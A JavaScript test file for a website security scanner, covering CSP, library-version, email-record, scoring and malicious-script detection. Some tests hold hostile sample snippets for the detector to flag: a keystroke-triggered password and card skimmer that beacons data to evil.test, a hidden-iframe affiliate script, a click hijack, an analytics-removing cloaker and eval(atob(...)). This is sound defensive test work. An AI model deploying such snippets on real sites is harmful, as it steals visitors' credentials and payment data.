import test from 'node:test';
import assert from 'node:assert/strict';
import { siteOf, normalizeTarget, compareVersions, levenshtein, maskSecret } from '../src/core/util.js';
import { evaluateCsp, parseCsp } from '../src/core/csp.js';
import { analyzeScript, lookalikeOf, iocMatch, findSecrets, libsFromUrl, vulnerableLibs, OFFLINE_ADVISORIES, findSinks, advisoriesFromRetire, libsFromRetire, MALICIOUS_AT, SUSPICIOUS_AT } from '../src/core/scripts.js';
import { parseSpf, parseTags } from '../src/core/checks/email.js';
import { parseHsts } from '../src/core/checks/headers.js';
import { scoreResults, gradeFor, prioritize } from '../src/core/scoring.js';
import { runChecks } from '../src/core/engine.js';
import { pass, fail, warn, fromIssues } from '../src/core/result.js';

test('siteOf finds the registrable site', () => {
    assert.equal(siteOf('www.example.com'), 'example.com');
    assert.equal(siteOf('a.b.example.co.jp'), 'example.co.jp');
    assert.equal(siteOf('shop.example.com.au'), 'example.com.au');
    assert.equal(siteOf('user.github.io'), 'user.github.io');
    assert.equal(siteOf('d111.cloudfront.net'), 'd111.cloudfront.net');
    assert.equal(siteOf('192.168.1.10'), '192.168.1.10');
    assert.equal(siteOf('localhost'), 'localhost');
});

test('normalizeTarget accepts domains and URLs and rejects the rest', () => {
    assert.equal(normalizeTarget('Example.com').href, 'https://example.com/');
    assert.equal(normalizeTarget('http://example.com/a#b').href, 'http://example.com/a');
    assert.throws(() => normalizeTarget(''), /Enter a domain/);
    assert.throws(() => normalizeTarget('ftp://example.com'), /Only http/);
    assert.throws(() => normalizeTarget('exa mple'), /domain or a URL|not valid/);
});

test('compareVersions orders versions', () => {
    assert.equal(compareVersions('1.12.4', '3.5.0'), -1);
    assert.equal(compareVersions('3.5.0', '3.5.0'), 0);
    assert.equal(compareVersions('3.10.0', '3.9.9'), 1);
    assert.equal(compareVersions('3.5.0-rc1', '3.5.0'), -1);
    assert.equal(compareVersions('4.17', '4.17.21'), -1);
});

test('levenshtein and maskSecret', () => {
    assert.equal(levenshtein('adtargett.com', 'adtarget.com'), 1);
    // Assembled at run time so no key-shaped literal sits in the repository.
    const fake = ['sk', 'live', 'abcdefghijklmnopqrstuv'].join('_');
    assert.equal(maskSecret(fake).includes('abcdefgh'), false);
    assert.match(maskSecret(fake), /^sk_l\.\.\. \(30 characters\)$/);
});

test('CSP: a nonce policy with strict-dynamic is strict', () => {
    const r = evaluateCsp("script-src 'nonce-abc' 'strict-dynamic' https: 'unsafe-inline'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'; report-to x");
    assert.equal(r.issues.filter((i) => i.severity !== 'info').length, 0);
    assert.equal(r.strict, true);
});

test('CSP: unsafe-inline, wildcards and missing directives are reported', () => {
    const r = evaluateCsp("default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval' https: cdn.jsdelivr.net");
    const text = r.issues.map((i) => i.text).join('\n');
    assert.match(text, /unsafe-inline/);
    assert.match(text, /unsafe-eval/);
    assert.match(text, /from anywhere/);
    assert.match(text, /bypass/);
    assert.match(text, /object-src|base-uri/);
    assert.equal(r.strict, false);
    assert.equal(parseCsp('a b; a c').get('a').join(), 'b');
});

test('CSP: no script restriction at all is high', () => {
    const r = evaluateCsp("frame-ancestors 'none'");
    assert.equal(r.issues[0].severity, 'high');
});

test('scripts: published indicator domains and look-alikes', () => {
    assert.equal(iocMatch('cdn.polyfill.io'), 'polyfill.io');
    assert.equal(iocMatch('example.com'), null);
    assert.equal(lookalikeOf('cdn.sdk-amazonaws.com'), 'amazonaws.com');
    assert.equal(lookalikeOf('adtargett.com'), 'adtarget.com');
    assert.equal(lookalikeOf('s3.amazonaws.com'), null);
    assert.equal(lookalikeOf('cdn.example.com'), null);
    const r = analyzeScript({ src: 'https://tags.adtargett.com/t.js', host: 'tags.adtargett.com', thirdParty: true, text: '' });
    assert.ok(r.points >= MALICIOUS_AT);
});

test('scripts: clickless affiliate pattern is flagged', () => {
    const text = "var d=document;var f=d['c'+'r'+'e'+'a'+'t'+'e'+'E'+'l'+'e'+'m'+'e'+'n'+'t']('iframe');f.referrerPolicy='no-referrer';f.style='width:1px;position:absolute;left:-9999px;visibility:hidden';fetch('https://ipapi.co/json').then(function(){}).catch(()=>{});";
    const r = analyzeScript({ inline: true, text, thirdParty: false });
    const ids = r.signals.map((s) => s.id);
    assert.ok(ids.includes('split-names'));
    assert.ok(ids.includes('hidden-frame'));
    assert.ok(ids.includes('geo-gate'));
    assert.ok(r.points >= MALICIOUS_AT);
});

test('scripts: click hijack, cloaker and decode-and-run are flagged', () => {
    const hijack = "el.addEventListener('click',function(e){e.preventDefault();e.stopPropagation();window.open(t.link,\"_blank\");setTimeout(function(){window.location.href=r},200)})";
    assert.ok(analyzeScript({ inline: true, text: hijack }).signals.some((s) => s.id === 'click-hijack'));
    const cloak = "if(p.get('utm_medium')==='cpc'&&window.innerWidth<477&&document.cookie.indexOf('_cart_dr')<0){document.querySelectorAll('script').forEach(function(s){if(/hotjar|clarity\\.ms|logrocket|bugsnag/.test(s.src))s.remove()});window.google_ad_modifications=null}";
    const ids = analyzeScript({ inline: true, text: cloak }).signals.map((s) => s.id);
    assert.ok(ids.includes('kills-analytics'));
    assert.ok(ids.includes('ad-swap'));
    assert.ok(ids.includes('visitor-gate'));
    assert.ok(analyzeScript({ inline: true, text: 'eval(atob("YWxlcnQoMSk="))' }).points >= SUSPICIOUS_AT);
});

test('scripts: ordinary code is not flagged', () => {
    const text = "document.querySelector('#menu').addEventListener('click',()=>{nav.classList.toggle('open')});fetch('/api/cart').then(r=>r.json()).then(render);";
    assert.equal(analyzeScript({ src: 'https://shop.example/app.js', host: 'shop.example', thirdParty: false, text }).points, 0);
    assert.equal(analyzeScript({ src: 'https://www.googletagmanager.com/gtm.js', host: 'www.googletagmanager.com', thirdParty: true, text: '' }).points, 0);
});

test('secrets are found and never returned in full', () => {
    // Assembled at run time so no key-shaped literal sits in the repository.
    const aws = ['AKIA', 'IOSFODNN7EXAMPLE'].join('');
    const stripe = 'sk_live_' + 'a'.repeat(24);
    const found = findSecrets('var k="' + aws + '"; var s="' + stripe + '";');
    assert.deepEqual(found.map((f) => f.kind).sort(), ['AWS access key ID', 'Stripe secret key']);
    assert.ok(found.every((f) => !f.masked.includes('IOSFODNN') && !f.masked.includes('aaaaaaaa')));
    assert.equal(findSecrets('nothing to see').length, 0);
});

test('libraries: versions from URLs and advisories', () => {
    assert.deepEqual(libsFromUrl('https://code.jquery.com/jquery-1.12.4.min.js').map((l) => l.name + ' ' + l.version), ['jquery 1.12.4']);
    assert.deepEqual(libsFromUrl('https://cdn.jsdelivr.net/npm/bootstrap@4.1.0/dist/js/bootstrap.min.js').map((l) => l.name + ' ' + l.version), ['bootstrap 4.1.0']);
    assert.deepEqual(libsFromUrl('https://cdnjs.cloudflare.com/ajax/libs/jqueryui/1.12.1/jquery-ui.min.js').map((l) => l.name + ' ' + l.version), ['jquery-ui 1.12.1']);
    assert.deepEqual(libsFromUrl('https://shop.example/app.js'), []);
    const hits = vulnerableLibs([{ name: 'jquery', version: '1.12.4' }, { name: 'jquery', version: '3.7.1' }, { name: 'bootstrap', version: '4.1.0' }, { name: 'bootstrap', version: '3.4.1' }], OFFLINE_ADVISORIES);
    // Bootstrap 3 and 4 are end of life, so even their last releases are listed.
    assert.deepEqual(hits.map((h) => h.name + ' ' + h.version), ['jquery 1.12.4', 'bootstrap 4.1.0', 'bootstrap 3.4.1']);
});

test('libraries: retire.js repository format', () => {
    const repo = { jquery: { vulnerabilities: [{ below: '3.5.0', severity: 'medium', identifiers: { CVE: ['CVE-2020-11022'], summary: 'XSS' }, info: ['https://x'] }], extractors: { uri: ['/(§§version§§)/jquery(\\.min)?\\.js'], filename: ['jquery-(§§version§§)(\\.min)?\\.js'], filecontent: ['/\\*! jQuery v(§§version§§)'] } } };
    assert.equal(advisoriesFromRetire(repo)[0].id, 'CVE-2020-11022');
    assert.equal(libsFromRetire(repo, 'https://cdn.x/ajax/libs/jquery/3.3.1/jquery.min.js', '')[0].version, '3.3.1');
    assert.equal(libsFromRetire(repo, 'https://cdn.x/vendor.js', '/*! jQuery v2.2.4 | (c) */')[0].version, '2.2.4');
});

test('sinks: URL data written as HTML, and unchecked postMessage', () => {
    assert.ok(findSinks('el.innerHTML = "<b>" + location.hash.slice(1)').some((s) => s.id === 'dom-xss'));
    assert.ok(findSinks("window.addEventListener('message', function(e){ run(e.data); })").some((s) => s.id === 'postmessage'));
    assert.equal(findSinks("window.addEventListener('message', function(e){ if (e.origin !== 'https://a.example') return; run(e.data); })").length, 0);
});

test('email and HSTS parsers', () => {
    const spf = parseSpf('v=spf1 include:_spf.google.com include:sendgrid.net mx a ~all');
    assert.equal(spf.all, '~');
    assert.equal(spf.lookups, 4);
    assert.deepEqual(spf.includes, ['_spf.google.com', 'sendgrid.net']);
    assert.equal(parseSpf('v=spf1 +all').all, '+');
    assert.equal(parseSpf('v=spf1 all').all, '+');
    assert.equal(parseTags('v=DMARC1; p=reject; rua=mailto:a@b.c').p, 'reject');
    assert.deepEqual(parseHsts('max-age=31536000; includeSubDomains; preload'), { maxAge: 31536000, includeSubDomains: true, preload: true });
});

test('scoring: weights, caps, grades and coverage', () => {
    const r = (id, category, weight, result) => ({ id, category, title: id, weight, ...result });
    const clean = scoreResults([r('a', 'headers', 4, pass('ok')), r('b', 'email', 4, pass('ok')), r('c', 'dns', 1, { status: 'skip', severity: 'info' })]);
    assert.equal(clean.score, 100);
    assert.equal(clean.grade, 'A+');
    assert.equal(clean.coverage, 67);
    assert.equal(clean.partial, false);
    assert.equal(scoreResults([r('a', 'dns', 1, pass('ok')), r('b', 'dns', 1, { status: 'skip' }), r('c', 'dns', 1, { status: 'skip' })]).partial, true);
    const capped = scoreResults([r('a', 'headers', 1, fail('critical', 'bad')), r('b', 'headers', 20, pass('ok')), r('c', 'email', 5, pass('ok'))]);
    assert.equal(capped.score, 39);
    assert.equal(capped.capped, true);
    assert.equal(capped.grade, 'F');
    const half = scoreResults([r('a', 'headers', 1, warn('low', 'meh'))]);
    assert.equal(half.score, 50);
    assert.equal(scoreResults([]).score, null);
    assert.equal(gradeFor(85), 'A');
    assert.equal(gradeFor(39), 'F');
    const order = prioritize([r('w', 'dns', 1, warn('high', 'x')), r('f', 'dns', 1, fail('medium', 'x')), r('c', 'dns', 1, fail('critical', 'x')), r('p', 'dns', 1, pass('x'))]);
    assert.deepEqual(order.map((x) => x.id), ['c', 'w', 'f']);
});

test('fromIssues picks the worst severity and collects actions once', () => {
    const out = fromIssues([{ severity: 'low', text: 'a', action: 'fix' }, { severity: 'high', text: 'b', action: 'fix' }], 'fine');
    assert.equal(out.status, 'fail');
    assert.equal(out.severity, 'high');
    assert.deepEqual(out.actions, ['fix']);
    assert.equal(fromIssues([], 'fine').status, 'pass');
});

test('engine: skips, errors, timeouts, solo order and cancellation', async () => {
    const events = [];
    const ran = [];
    const checks = [
        { id: 'ok', category: 'dns', title: 'ok', run: async () => { ran.push('ok'); return pass('fine'); } },
        { id: 'needs', category: 'dns', title: 'needs', needs: ['page'], run: async () => pass('no') },
        { id: 'boom', category: 'dns', title: 'boom', run: async () => { throw new Error('kaput'); } },
        { id: 'slow', category: 'dns', title: 'slow', timeout: 20, run: () => new Promise(() => {}) },
        { id: 'solo', category: 'dns', title: 'solo', solo: true, run: async () => { ran.push('solo'); return pass('last'); } },
        { id: 'late', category: 'dns', title: 'late', run: async () => { ran.push('late'); return pass('fine'); } }
    ];
    const results = await runChecks(checks, { caps: new Set(['dns']) }, { concurrency: 2, onEvent: (e) => events.push(e.type) });
    assert.deepEqual(results.map((r) => r.status), ['pass', 'skip', 'error', 'error', 'pass', 'pass']);
    assert.match(results[1].summary, /on the site itself/);
    assert.match(results[2].summary, /kaput/);
    assert.match(results[3].summary, /took longer/);
    assert.equal(ran[ran.length - 1], 'solo');
    assert.equal(events.filter((e) => e === 'check-end').length, 6);
    const ctl = new AbortController();
    ctl.abort();
    const cancelled = await runChecks(checks.slice(0, 1), { caps: new Set(), signal: ctl.signal });
    assert.equal(cancelled[0].status, 'skip');
});

// Regressions found in an outside review.

test('CSP: two policies in one header are both honoured', () => {
    const r = evaluateCsp("frame-ancestors 'none', default-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'");
    assert.equal(r.policies, 2);
    assert.ok(!r.issues.some((i) => i.severity === 'high'), r.issues.map((i) => i.text).join(' | '));
    assert.deepEqual(r.frameAncestors, ["'none'"]);
    // A weakness that every policy has is still reported.
    assert.ok(evaluateCsp("script-src 'unsafe-inline', script-src 'unsafe-inline' https:").issues.some((i) => /unsafe-inline/.test(i.text)));
});

test('CSP: script-src-elem is the directive that is judged', () => {
    const r = evaluateCsp("script-src 'self'; script-src-elem 'unsafe-inline' *; object-src 'none'; base-uri 'none'");
    assert.ok(r.issues.some((i) => /unsafe-inline/.test(i.text)));
});

test('versions: a missing part counts as zero', () => {
    assert.equal(compareVersions('3.5', '3.5.0'), 0);
    assert.equal(compareVersions('3.0', '3.0.0'), 0);
    assert.equal(compareVersions('3.5', '3.5.1'), -1);
    assert.equal(vulnerableLibs([{ name: 'jquery', version: '3.5' }], OFFLINE_ADVISORIES).length, 0);
});

test('scripts: short indicator domains do not match inside other words', () => {
    assert.equal(analyzeScript({ inline: true, text: 'var o = adrs.merge(a, b); maper.information();' }).points, 0);
    assert.ok(analyzeScript({ inline: true, text: 'load("https://cdn.polyfill.io/v3/polyfill.min.js")' }).signals.some((s) => s.id === 'ioc-ref'));
});

test('scripts: real vendors and ordinary look-alike words are left alone', () => {
    assert.equal(lookalikeOf('browser.sentry-cdn.com'), null);
    assert.equal(lookalikeOf('www.youtube-nocookie.com'), null);
    assert.equal(lookalikeOf('cooking.com'), null);
    const sdk = "var f=document.querySelector('input[name=cardnumber]').value;fetch('/pay',{body:JSON.stringify({card_number:f,cvv:c})});document.addEventListener('keydown',h);navigator.sendBeacon('/t')";
    assert.equal(analyzeScript({ src: 'https://js.stripe.com/v3/', host: 'js.stripe.com', thirdParty: true, text: sdk }).points, 0);
    assert.ok(analyzeScript({ src: 'https://cdn.unknown-host.example/x.js', host: 'cdn.unknown-host.example', thirdParty: true, text: sdk }).points >= SUSPICIOUS_AT);
});

test('sinks: a timer that only passes the URL as an argument is not flagged', () => {
    assert.equal(findSinks('setTimeout(track, 500, location.href);').length, 0);
    assert.ok(findSinks('setTimeout(location.hash.slice(1), 10);').some((s) => s.id === 'eval-url'));
});

// Second review.

test('CSP: differently worded policies do not hide a script weakness', () => {
    const r = evaluateCsp("default-src 'self'; script-src 'unsafe-inline'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none', frame-ancestors 'none'");
    assert.ok(r.issues.some((i) => /unsafe-inline/.test(i.text)), r.issues.map((i) => i.text).join(' | '));
    // One policy restricts scripts properly, so the weak one is covered.
    assert.ok(!evaluateCsp("script-src 'unsafe-inline' *, script-src 'self'; object-src 'none'; base-uri 'none'").issues.some((i) => i.severity === 'high'));
    assert.deepEqual(evaluateCsp("frame-ancestors *, frame-ancestors 'none'").frameAncestors, ["'none'"]);
    assert.ok(evaluateCsp("script-src-elem 'self'; script-src-attr 'unsafe-inline'; object-src 'none'; base-uri 'none'").issues.some((i) => /event handlers/.test(i.text)));
});

test('versions: pre-releases and build metadata', () => {
    assert.equal(compareVersions('1.13.0', '1.13.0-2'), 1);
    assert.equal(compareVersions('1.13.0-0', '1.13.0-2'), -1);
    assert.equal(compareVersions('3.5.0+build1', '3.5.0'), 0);
    assert.equal(vulnerableLibs([{ name: 'underscore', version: '1.13.0' }], OFFLINE_ADVISORIES).length, 0);
    assert.equal(vulnerableLibs([{ name: 'underscore', version: '1.13.0-1' }], OFFLINE_ADVISORIES).length, 1);
});

test('scripts: a shared CDN is not a trusted vendor', () => {
    const text = 'document.addEventListener("keydown",()=>navigator.sendBeacon("https://evil.test",btoa(document.querySelector("input[type=password]").value+cc_num)))';
    assert.ok(analyzeScript({ src: 'https://cdn.jsdelivr.net/gh/x/y/s.js', host: 'cdn.jsdelivr.net', thirdParty: true, text }).points >= SUSPICIOUS_AT);
    assert.equal(findSinks("setTimeout(x => location.href = '/', 100)").length, 0);
});

test('engine keeps a weight of zero, and such checks are not counted', async () => {
    const results = await runChecks([{ id: 'z', category: 'dns', title: 'z', weight: 0, run: async () => pass('fine') }, { id: 'w', category: 'dns', title: 'w', weight: 2, run: async () => fail('medium', 'bad') }], { caps: new Set() });
    assert.equal(results[0].weight, 0);
    const s = scoreResults(results);
    assert.equal(s.counted, 1);
    assert.equal(s.score, 0);
});

// Review round 4.
test('libraries: a build name after the version is not part of it', () => {
    const repo = { jquery: { vulnerabilities: [{ below: '3.5.0', identifiers: { CVE: ['CVE-2020-11022'] } }], extractors: { filename: ['jquery-(§§version§§)(\\.min)?\\.js'], uri: ['/(jquery|jq)/(§§version§§)/jquery(\\.min)?\\.js'] } } };
    assert.equal(libsFromRetire(repo, 'https://cdn.example/jquery-3.5.0.min.js', '')[0].version, '3.5.0');
    assert.equal(libsFromRetire(repo, 'https://cdn.example/jquery-3.5.0.slim.min.js', '')[0].version, '3.5.0');
    assert.equal(libsFromRetire(repo, 'https://cdn.example/jquery-3.5.0-beta.1.js', '')[0].version, '3.5.0-beta.1');
    // A group earlier in the pattern is not taken for the version.
    assert.equal(libsFromRetire(repo, 'https://cdn.example/libs/jq/1.9.1/jquery.min.js', '')[0].version, '1.9.1');
    const libs = libsFromRetire(repo, 'https://cdn.example/jquery-3.5.0.min.js', '');
    assert.equal(vulnerableLibs(libs, advisoriesFromRetire(repo)).length, 0);
});

test('fromIssues keeps the worst findings when the list is cut', () => {
    const issues = Array.from({ length: 15 }, (v, i) => ({ severity: 'medium', text: 'm' + i, action: 'fix m' })).concat([{ severity: 'critical', text: 'key', action: 'revoke' }]);
    const r = fromIssues(issues, '', { max: 5 });
    assert.equal(r.severity, 'critical');
    assert.equal(r.evidence.length, 5);
    assert.equal(r.evidence[0], 'key');
    assert.equal(r.max, undefined);
});

test('SPF: macros are not looked up and one unreadable include does not lose the check', async () => {
    const { countLookups } = await import('../src/core/checks/email.js');
    const asked = [];
    const records = { 'a.example': ['v=spf1 include:%{i}._ip.%{d}._spf.vendor.example include:b.example include:broken.example ~all'], 'b.example': ['v=spf1 mx redirect=never.example -all'] };
    const ctx = { net: { txt: async (name) => { asked.push(name); if (name === 'broken.example') { throw new Error('HTTP 400'); } return records[name] || []; } } };
    assert.equal(await countLookups(ctx, 'a.example', new Set()), 5);
    assert.deepEqual(asked, ['a.example', 'b.example', 'broken.example']);
});

// Review round 6.
test('engine: a check cut off by cancel is not used, the solo check keeps its result', async () => {
    const ctl = new AbortController();
    const checks = [
        // Reads its own cancelled request as a finding, as a careless check would.
        { id: 'fooled', category: 'dns', title: 'fooled', run: async () => { ctl.abort(); return fail('high', 'The site is down.'); } },
        { id: 'watch', category: 'dns', title: 'watch', solo: true, run: async () => warn('medium', 'Seen before the stop.') }
    ];
    const results = await runChecks(checks, { caps: new Set(), signal: ctl.signal }, { concurrency: 1 });
    assert.equal(results[0].status, 'skip');
    assert.equal(results[0].summary, 'Scan cancelled.');
    // A solo check that had not started is skipped like any other.
    assert.equal(results[1].status, 'skip');
    const second = new AbortController();
    const solo = await runChecks([{ id: 'watch', category: 'dns', title: 'watch', solo: true, run: async () => { second.abort(); return warn('medium', 'Seen before the stop.'); } }], { caps: new Set(), signal: second.signal });
    assert.equal(solo[0].status, 'warn');
});

test('CSP: frame-ancestors is read whatever its letter case', () => {
    assert.deepEqual(evaluateCsp('frame-ancestors HTTPS:').frameAncestors, ['https:']);
    assert.deepEqual(evaluateCsp("frame-ancestors HTTPS:, frame-ancestors 'NONE'").frameAncestors, ["'none'"]);
});
